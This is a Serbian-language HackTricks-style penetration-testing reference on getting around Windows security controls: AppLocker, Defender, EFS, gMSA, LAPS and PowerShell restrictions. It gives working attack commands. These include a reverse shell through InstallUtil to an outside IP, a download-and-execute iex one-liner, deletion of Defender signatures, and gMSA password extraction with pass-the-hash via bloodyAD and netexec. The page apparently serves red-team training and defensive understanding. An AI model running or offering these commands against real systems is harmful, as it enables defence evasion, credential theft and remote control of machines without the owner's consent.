# <span class="translation-source-anchor" id="windows-security-controls"></span>Bezbednosne kontrole u Windowsu

{{#include ../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="applocker-policy"></span>AppLocker политика

Бела листа апликација је списак одобрених софтверских апликација или извршних датотека које смеју да буду присутне на систему и да се покрећу на њему. Циљ је да се окружење заштити од штетног малвера и неодобреног софтвера који није у складу са конкретним пословним потребама организације.

[AppLocker](https://docs.microsoft.com/en-us/windows/security/threat-protection/windows-defender-application-control/applocker/what-is-applocker) је Мајкрософтово **решење за белу листу апликација** које системским администраторима омогућава контролу над тим **које апликације и датотеке корисници могу да покрећу**. Омогућава **детаљну контролу** над извршним датотекама, скриптама, инсталационим датотекама програма Windows, DLL датотекама, упакованим апликацијама и инсталационим пакетима апликација.\
Организације често **блокирају cmd.exe и PowerShell.exe** и онемогућавају писање у одређене директоријуме, **али све то може да се заобиђе**.

### <span class="translation-source-anchor" id="check"></span>Провера

Проверите које су датотеке/екстензије на црној/белој листи:

```bash
Get-ApplockerPolicy -Effective -xml

Get-AppLockerPolicy -Effective | select -ExpandProperty RuleCollections

$a = Get-ApplockerPolicy -effective
$a.rulecollections
```

Ова путања у регистру садржи конфигурације и смернице које примењује AppLocker и омогућава увид у тренутни скуп правила која се спроводе на систему:

- `HKLM\Software\Policies\Microsoft\Windows\SrpV2`

### <span class="translation-source-anchor" id="bypass"></span>Zaobilaženje

- Корисне **директоријуме у које је могуће уписивати** за заобилажење AppLocker смерница: Ако AppLocker дозвољава покретање било чега унутар `C:\Windows\System32` или `C:\Windows`, постоје **директоријуми у које је могуће уписивати** које можете да искористите да **заобиђете ово**.

```
C:\Windows\System32\Microsoft\Crypto\RSA\MachineKeys
C:\Windows\System32\spool\drivers\color
C:\Windows\Tasks
C:\windows\tracing
```

- Уобичајено **поуздани** бинарни фајлови [**„LOLBAS-а“**](https://lolbas-project.github.io/) такође могу бити корисни за заобилажење AppLocker-а.
- **Лоше написана правила такође се могу заобићи**
  - На пример, **`<FilePathCondition Path="%OSDRIVE%*\allowed*"/>`** можете било где да направите **директоријум под називом `allowed`** и он ће бити дозвољен.
  - Организације се такође често усредсређују на **блокирање извршне датотеке `%System32%\WindowsPowerShell\v1.0\powershell.exe`**, али заборављају на **друге** [**локације извршних датотека PowerShell-а**](https://www.powershelladmin.com/wiki/PowerShell_Executables_File_System_Locations), као што су `%SystemRoot%\SysWOW64\WindowsPowerShell\v1.0\powershell.exe` или `PowerShell_ISE.exe`.
- **Примена DLL правила се веома ретко омогућава** због додатног оптерећења система и количине тестирања потребне да би се осигурало да ништа неће престати да ради. Зато ће **коришћење DLL-ова као скривених улазних тачака помоћи у заобилажењу AppLocker-а**.
- Можете да користите [**ReflectivePick**](https://github.com/PowerShellEmpire/PowerTools/tree/master/PowerPick) или [**SharpPick**](https://github.com/PowerShellEmpire/PowerTools/tree/master/PowerPick) да бисте **извршили PowerShell** код у било ком процесу и заобишли AppLocker. За више информација погледајте: [https://hunter2.gitbook.io/darthsidious/defense-evasion/bypassing-applocker-and-powershell-contstrained-language-mode](https://hunter2.gitbook.io/darthsidious/defense-evasion/bypassing-applocker-and-powershell-contstrained-language-mode).<sup>[[4]](#references)</sup>

## <span class="translation-source-anchor" id="credentials-storage"></span>Складиштење акредитива

### <span class="translation-source-anchor" id="security-accounts-manager-sam"></span>Менаџер безбедносних налога (SAM)

Локални акредитиви се налазе у овој датотеци, а лозинке су хеширане.

### <span class="translation-source-anchor" id="local-security-authority-lsa---lsass"></span>Локални безбедносни ауторитет (LSA) — LSASS

**Акредитиви** (хеширани) се **чувају** у **меморији** овог подсистема ради јединствене пријаве (SSO).\
**LSA** управља локалном **безбедносном политиком** (политиком лозинки, дозволама корисника...), **аутентификацијом**, **приступним токенима**...\
LSA ће **проверити** достављене акредитиве у датотеци **SAM** (при локалној пријави) и **комуницирати** са **контролером домена** ради аутентификације корисника домена.

**Акредитиви** се **чувају** унутар **процеса LSASS**: Kerberos тикети, NT и LM хешеви, као и лозинке које се лако дешифрују.

### <span class="translation-source-anchor" id="lsa-secrets"></span>LSA тајне

LSA може да сачува неке акредитиве на диску:

- Лозинка налога рачунара у Active Directory-ју (недоступан контролер домена).
- Лозинке налога Windows услуга
- Лозинке за заказане задатке
- Остало (лозинке апликација IIS...)

### NTDS.dit

То је база података Active Directory-ја. Присутна је само на контролерима домена.

## Defender

[**Microsoft Defender**](https://en.wikipedia.org/wiki/Microsoft_Defender) је антивирусни програм доступан у Windows 10 и Windows 11, као и у верзијама Windows Server-а. Он **блокира** уобичајене алате за пенетрационо тестирање као што је **`WinPEAS`**. Међутим, постоје начини да се **заобиђу ове заштите**.

### <span class="translation-source-anchor" id="check-1"></span>Провера

Да бисте проверили **статус** програма **Defender** , можете да извршите PS командлет **`Get-MpComputerStatus`** (проверите вредност **`RealTimeProtectionEnabled`** да бисте сазнали да ли је активна):

<pre class="language-powershell"><code class="lang-powershell">PS C:\> Get-MpComputerStatus

[...]
AntispywareEnabled              : True
AntispywareSignatureAge         : 1
AntispywareSignatureLastUpdated : 12/6/2021 10:14:23 AM
AntispywareSignatureVersion     : 1.323.392.0
AntivirusEnabled                : True
[...]
NISEnabled                      : False
NISEngineVersion                : 0.0.0.0
[...]
<strong>RealTimeProtectionEnabled       : True
</strong>RealTimeScanDirection           : 0
PSComputerName                  :
</code></pre>

Можете га и пописати помоћу:

```bash
WMIC /Node:localhost /Namespace:\\root\SecurityCenter2 Path AntiVirusProduct Get displayName /Format:List
wmic /namespace:\\root\securitycenter2 path antivirusproduct
sc query windefend

#Delete all rules of Defender (useful for machines without internet access)
"C:\Program Files\Windows Defender\MpCmdRun.exe" -RemoveDefinitions -All
```

## <span class="translation-source-anchor" id="encrypted-file-system-efs"></span>Шифровани систем датотека (EFS)

EFS штити датотеке шифровањем помоћу **симетричног кључа** , познатог као **кључ за шифровање датотеке (FEK)**. Овај кључ се шифрује корисниковим **јавним кључем** и чува у **алтернативном току података** $EFS шифроване датотеке. Када је потребно дешифровање, одговарајући **приватни кључ** корисниковог дигиталног сертификата користи се за дешифровање FEK-а из тока $EFS. Више детаља можете пронаћи [овде](https://en.wikipedia.org/wiki/Encrypting_File_System).

**Сценарији дешифровања без покретања радње од стране корисника** обухватају:

- Kada se datoteke ili fascikle premeste na sistem datoteka koji ne podržava EFS, poput [FAT32](https://en.wikipedia.org/wiki/File_Allocation_Table), automatski se dešifruju.
- Šifrovane datoteke koje se šalju preko mreže pomoću protokola SMB/CIFS dešifruju se pre prenosa.

Ovaj metod šifrovanja omogućava vlasniku **transparentan pristup** šifrovanim datotekama. Međutim, samo promena lozinke vlasnika i prijavljivanje neće omogućiti dešifrovanje.

**Ključne stavke**:

- EFS koristi simetrični FEK, šifrovan javnim ključem korisnika.
- Za dešifrovanje se koristi privatni ključ korisnika za pristup FEK-u.
- Automatsko dešifrovanje se odvija pod određenim uslovima, na primer pri kopiranju na FAT32 ili prenosu preko mreže.
- Vlasnik može da pristupi šifrovanim datotekama bez dodatnih koraka.

### <span class="translation-source-anchor" id="check-efs-info"></span>Provera informacija o EFS-u

Proverite da li je **korisnik** **koristio** ovu **uslugu** tako što ćete proveriti da li ova putanja postoji:`C:\users\<username>\appdata\roaming\Microsoft\Protect`

Proverite **ko** ima **pristup** datoteci pomoću cipher /c \<file>\
Takođe možete da koristite `cipher /e` i `cipher /d` unutar fascikle da biste **šifrovali** i **dešifrovali** sve datoteke

### <span class="translation-source-anchor" id="decrypting-efs-files"></span>Dešifrovanje EFS datoteka

#### <span class="translation-source-anchor" id="being-authority-system"></span>Kao SYSTEM nalog

Ovaj način zahteva da **korisnik žrtva** ima **pokrenut** **proces** na računaru domaćinu. Ako je to slučaj, pomoću `meterpreter` sesije možete da se predstavljate kao token procesa korisnika (`impersonate_token` iz `incognito`). Ili možete jednostavno da `migrate` u proces korisnika.

#### <span class="translation-source-anchor" id="knowing-the-users-password"></span>Ako znate korisničku lozinku

Mimikatz dokumentuje kako da uvezete materijal korisničkog sertifikata/privatnog ključa i dešifrujete datoteke zaštićene EFS-om kada je lozinka poznata.<sup>[[6]](#references)</sup>

## <span class="translation-source-anchor" id="group-managed-service-accounts-gmsa"></span>Grupno upravljani servisni nalozi (gMSA)

Microsoft je razvio **grupno upravljane servisne naloge (gMSA)** kako bi pojednostavio upravljanje servisnim nalozima u IT infrastrukturi. Za razliku od tradicionalnih servisnih naloga za koje je često uključena opcija „**Lozinka nikada ne ističe**“, gMSA nalozi nude bezbednije rešenje kojim je lakše upravljati:

- **Automatsko upravljanje lozinkom**: gMSA nalozi koriste složenu lozinku od 240 znakova koja se automatski menja u skladu sa smernicama domena ili računara. Ovim procesom upravlja Microsoftova usluga distribucije ključeva (KDC), čime se eliminiše potreba za ručnim ažuriranjem lozinke.
- **Poboljšana bezbednost**: Ovi nalozi ne mogu da budu zaključani i ne mogu da se koriste za interaktivno prijavljivanje, čime se povećava njihova bezbednost.
- **Podrška za više hostova**: gMSA nalozi mogu da se dele na više hostova, što ih čini idealnim za usluge koje rade na više servera.
- **Могућност покретања заказаних задатака**: За разлику од налога услуга којима се управља, gMSA подржавају покретање заказаних задатака.
- **Поједностављено управљање SPN-овима**: Систем аутоматски ажурира назив принципала услуге (SPN) када дође до промена у подацима sAMaccount рачунара или његовом DNS имену, чиме се поједностављује управљање SPN-овима.

Лозинке за gMSA чувају се у LDAP својству _**msDS-ManagedPassword**_ и контролери домена (DC) их аутоматски ресетују сваких 30 дана. Ова лозинка, шифровани блок података познат као [MSDS-MANAGEDPASSWORD_BLOB](https://docs.microsoft.com/en-us/openspecs/windows_protocols/ms-adts/a9019740-3d73-46ef-a9ae-3ea8eb86ac2e), могу да преузму само овлашћени администратори и сервери на којима су инсталирани gMSA налози, чиме се обезбеђује сигурно окружење. За приступ овим информацијама потребна је безбедна веза, као што је LDAPS, или веза мора бити потврђена помоћу „Sealing & Secure“.

![Прослеђивање NTLM потврде идентитета ради преузимања лозинке за gMSA](../../images/asd1.png)<sup>[[1]](#references)</sup>

Ову лозинку можете прочитати помоћу алатке [**GMSAPasswordReader**](https://github.com/rvazarkar/GMSAPasswordReader)**:**<sup>[[2]](#references)</sup>

```
/GMSAPasswordReader --AccountName jkohler
```

[**Више информација потражите у архивираном оригиналном истраживању**](https://web.archive.org/web/20200724233424/https://cube0x0.github.io/Relaying-for-gMSA/).<sup>[[1]](#references)</sup>

Исто истраживање објашњава како **напад NTLM прослеђивањем** може да прибави **лозинку за gMSA** када је прослеђени принципал овлашћен да чита `msDS-ManagedPassword`.<sup>[[1]](#references)</sup>

### <span class="translation-source-anchor" id="abusing-acl-chaining-to-read-gmsa-managed-password-genericall---readgmsapassword"></span>Злоупотреба ланчаног повезивања ACL дозвола за читање управљане лозинке gMSA налога (GenericAll -> ReadGMSAPassword)

У многим окружењима корисници са малим привилегијама могу да дођу до тајни gMSA налога без компромитовања DC-а, злоупотребом погрешно конфигурисаних ACL дозвола објеката:<sup>[[3]](#references)</sup>

- Групи коју можете да контролишете (нпр. путем GenericAll/GenericWrite) додељена је дозвола `ReadGMSAPassword` над gMSA налогом.
- Када се додате у ту групу, стичете право да преко LDAP-а читате блок `msDS-ManagedPassword` за gMSA налог и из њега изведете употребљиве NTLM акредитиве.

Tipičan postupak:

1) Откријте путању помоћу BloodHound-а и означите своје принципале са почетним приступом као Owned. Потражите везе попут:
   - GroupA има GenericAll над GroupB; GroupB има ReadGMSAPassword над gMSA

2) Додајте себе у посредничку групу коју контролишете (пример помоћу алатке bloodyAD):

```bash
bloodyAD --host <DC.FQDN> -d <domain> -u <user> -p <pass> add groupMember <GroupWithReadGmsa> <user>
```

3) Прочитајте управљану лозинку gMSA налога преко LDAP-а и изведите NTLM хеш. NetExec аутоматизује издвајање `msDS-ManagedPassword` и конверзију у NTLM:

```bash
# Shows PrincipalsAllowedToReadPassword and computes NTLM automatically
netexec ldap <DC.FQDN> -u <user> -p <pass> --gmsa
# Account: mgtsvc$  NTLM: edac7f05cded0b410232b7466ec47d6f
```

4) Потврдите идентитет као gMSA користећи NTLM хеш (није потребна лозинка у отвореном тексту). Ако је налог члан групе Remote Management Users, WinRM ће радити директно:

```bash
# SMB / WinRM as the gMSA using the NT hash
netexec smb   <DC.FQDN> -u 'mgtsvc$' -H <NTLM>
netexec winrm <DC.FQDN> -u 'mgtsvc$' -H <NTLM>
```

Notes:
- За LDAP читање својства `msDS-ManagedPassword` потребно је заптивање (нпр. LDAPS или потписивање и заптивање). Алатке то обављају аутоматски.
- gMSA налозима се често додељују локална права, попут WinRM-а; проверите чланство у групама (нпр. Remote Management Users) како бисте испланирали бочно кретање.
- Ако вам је потребан само блок да бисте сами израчунали NTLM, погледајте структуру MSDS-MANAGEDPASSWORD_BLOB.

Друга ACL путања је додељивање права писања над самим gMSA објектом. `msDS-GroupMSAMembership` је безбедносни дескриптор који одређује који принципали могу да преузму управљану лозинку. Njegov GUID šeme je `888eedd6-ce04-df40-b462-b8a50e41ba38`. Tačan ACE `WriteProperty` za taj atribut, dodeljen grupi koju kontrolišete, može biti način da se promeni lista čitalaca; to nije isto što i već biti naveden kao čitalac. Pre nego što putanju smatrate upotrebljivom, proverite kompletnu DACL, ACE-ove za zabranu i nasleđene ACE-ove, kao i efektivne dozvole. Za novo članstvo u grupi potreban je i osvežen token/sesija pre pokušaja čitanja lozinke.<sup>[[7]](#references)</sup>



## LAPS

Rešenje **Local Administrator Password Solution (LAPS)**, koje je dostupno za preuzimanje na sajtu [Microsoft](https://www.microsoft.com/en-us/download/details.aspx?id=46899), omogućava upravljanje lozinkama lokalnog administratora. Ove lozinke, koje su **nasumične**, jedinstvene i **redovno se menjaju**, čuvaju se centralno u usluzi Active Directory. Pristup ovim lozinkama ograničen je ACL-ovima na ovlašćene korisnike. Kada su dodeljene dovoljne dozvole, omogućeno je čitanje lozinki lokalnog administratora.


{{#ref}}
../active-directory-methodology/laps.md
{{#endref}}

## <span class="translation-source-anchor" id="ps-constrained-language-mode"></span>Ograničeni jezički režim za PS

PowerShell [**Ograničeni jezički režim**](https://devblogs.microsoft.com/powershell/powershell-constrained-language-mode/) **ograničava mnoge funkcije** potrebne za efikasno korišćenje PowerShell-a, kao što su blokiranje COM objekata, dozvoljavanje samo odobrenih .NET tipova, tokovi rada zasnovani na XAML-u, PowerShell klase i drugo.

### <span class="translation-source-anchor" id="check-2"></span>**Proverite**

```bash
$ExecutionContext.SessionState.LanguageMode
#Values could be: FullLanguage or ConstrainedLanguage
```

### <span class="translation-source-anchor" id="bypass-1"></span>Zaobilaženje

```bash
#Easy bypass
Powershell -version 2
```

Na aktuelnim verzijama Windows-a taj zaobilazni postupak više ne funkcioniše, ali možete koristiti [**PSByPassCLM**](https://github.com/padovah4ck/PSByPassCLM).\
**Da biste ga kompajlirali, možda ćete morati** **da** _**dodate referencu**_ -> _pregledate_ ->_pregledate_ -> dodate `C:\Windows\Microsoft.NET\assembly\GAC_MSIL\System.Management.Automation\v4.0_3.0.0.0\31bf3856ad364e35\System.Management.Automation.dll` i **promenite projekat na .Net4.5**.

#### <span class="translation-source-anchor" id="direct-bypass"></span>Direktno zaobilaženje:

```bash
C:\Windows\Microsoft.NET\Framework64\v4.0.30319\InstallUtil.exe /logfile= /LogToConsole=true /U c:\temp\psby.exe
```

#### <span class="translation-source-anchor" id="reverse-shell"></span>Obrnuta ljuska:

```bash
C:\Windows\Microsoft.NET\Framework64\v4.0.30319\InstallUtil.exe /logfile= /LogToConsole=true /revshell=true /rhost=10.10.13.206 /rport=443 /U c:\temp\psby.exe
```

Možete koristiti [**ReflectivePick**](https://github.com/PowerShellEmpire/PowerTools/tree/master/PowerPick) ili [**SharpPick**](https://github.com/PowerShellEmpire/PowerTools/tree/master/PowerPick) da **izvršite Powershell** kod u bilo kom procesu i zaobiđete ograničeni režim. Za više informacija pogledajte: [https://hunter2.gitbook.io/darthsidious/defense-evasion/bypassing-applocker-and-powershell-contstrained-language-mode](https://hunter2.gitbook.io/darthsidious/defense-evasion/bypassing-applocker-and-powershell-contstrained-language-mode).<sup>[[4]](#references)</sup>

## <span class="translation-source-anchor" id="ps-execution-policy"></span>Pravilo izvršavanja PS-a

Podrazumevano je podešeno na **restricted (ograničeno).** Glavni načini za zaobilaženje ovog pravila:

```bash
1º Just copy and paste inside the interactive PS console
2º Read en Exec
Get-Content .runme.ps1 | PowerShell.exe -noprofile -
3º Read and Exec
Get-Content .runme.ps1 | Invoke-Expression
4º Use other execution policy
PowerShell.exe -ExecutionPolicy Bypass -File .runme.ps1
5º Change users execution policy
Set-Executionpolicy -Scope CurrentUser -ExecutionPolicy UnRestricted
6º Change execution policy for this session
Set-ExecutionPolicy Bypass -Scope Process
7º Download and execute:
powershell -nop -c "iex(New-Object Net.WebClient).DownloadString('http://bit.ly/1kEgbuH')"
8º Use command switch
Powershell -command "Write-Host 'My voice is my passport, verify me.'"
9º Use EncodeCommand
$command = "Write-Host 'My voice is my passport, verify me.'" $bytes = [System.Text.Encoding]::Unicode.GetBytes($command) $encodedCommand = [Convert]::ToBase64String($bytes) powershell.exe -EncodedCommand $encodedCommand
```

Više informacija možete pronaći [ovde](https://blog.netspi.com/15-ways-to-bypass-the-powershell-execution-policy/)<sup>[[5]](#references)</sup>

## <span class="translation-source-anchor" id="security-support-provider-interface-sspi"></span>Interfejs provajdera bezbednosne podrške (SSPI)

To je API koji se može koristiti za autentifikaciju korisnika.

SSPI бира одговарајући протокол за потврду идентитета за две машине које комуницирају, дајући предност Kerberos-у када је доступан. Ове протоколе имплементирају добављачи безбедносне подршке (SSP), који се инсталирају као DLL датотеке у оперативном систему Windows; оба крајња система морају да подржавају договореног добављача.

### <span class="translation-source-anchor" id="main-ssps"></span>Главни SSP-ови

- **Kerberos**: Пожељни избор
  - %windir%\Windows\System32\kerberos.dll
- **NTLMv1** и **NTLMv2**: Разлози компатибилности
  - %windir%\Windows\System32\msv1_0.dll
- **Digest**: Веб-сервери и LDAP, лозинка у облику MD5 хеша
  - %windir%\Windows\System32\Wdigest.dll
- **Schannel**: SSL и TLS
  - %windir%\Windows\System32\Schannel.dll
- **Negotiate**: Користи се за преговарање о протоколу који ће се користити (Kerberos или NTLM, при чему је Kerberos подразумевани избор)
  - %windir%\Windows\System32\lsasrv.dll

#### <span class="translation-source-anchor" id="the-negotiation-could-offer-several-methods-or-only-one"></span>Преговарањем се може понудити више метода или само једна.

<a id="uac"></a>

## <span class="translation-source-anchor" id="uac---user-account-control"></span>UAC — контрола корисничког налога

[Контрола корисничког налога (UAC)](https://docs.microsoft.com/en-us/windows/security/identity-protection/user-account-control/how-user-account-control-works) је функција која омогућава **захтев за сагласност за активности са повишеним привилегијама**.


{{#ref}}
uac-user-account-control.md
{{#endref}}

## <span class="translation-source-anchor" id="references"></span>Literatura

- [1] [Relay напади на gMSA – cube0x0 (Internet Archive)](https://web.archive.org/web/20200724233424/https://cube0x0.github.io/Relaying-for-gMSA/)
- [2] [GMSAPasswordReader](https://github.com/rvazarkar/GMSAPasswordReader)
- [3] [HTB Sendai – 0xdf: gMSA преко повезивања дозвола са WinRM-ом](https://0xdf.gitlab.io/2025/08/28/htb-sendai.html)
- [4] [darthsidious – Заобилажење AppLocker-а и ограниченог језичког режима PowerShell-а](https://hunter2.gitbook.io/darthsidious/defense-evasion/bypassing-applocker-and-powershell-contstrained-language-mode)
- [5] [NetSPI – 15 начина за заобилажење смерница за извршавање PowerShell-а](https://blog.netspi.com/15-ways-to-bypass-the-powershell-execution-policy/)
- [6] [howto ~ дешифровање EFS датотека](https://github.com/gentilkiwi/mimikatz/wiki/howto-~-decrypt-EFS-files)
- [7] [Microsoft - атрибут ms-DS-GroupMSAMembership](https://learn.microsoft.com/en-us/windows/win32/adschema/a-msds-groupmsamembership)

{{#include ../../banners/hacktricks-training.md}}
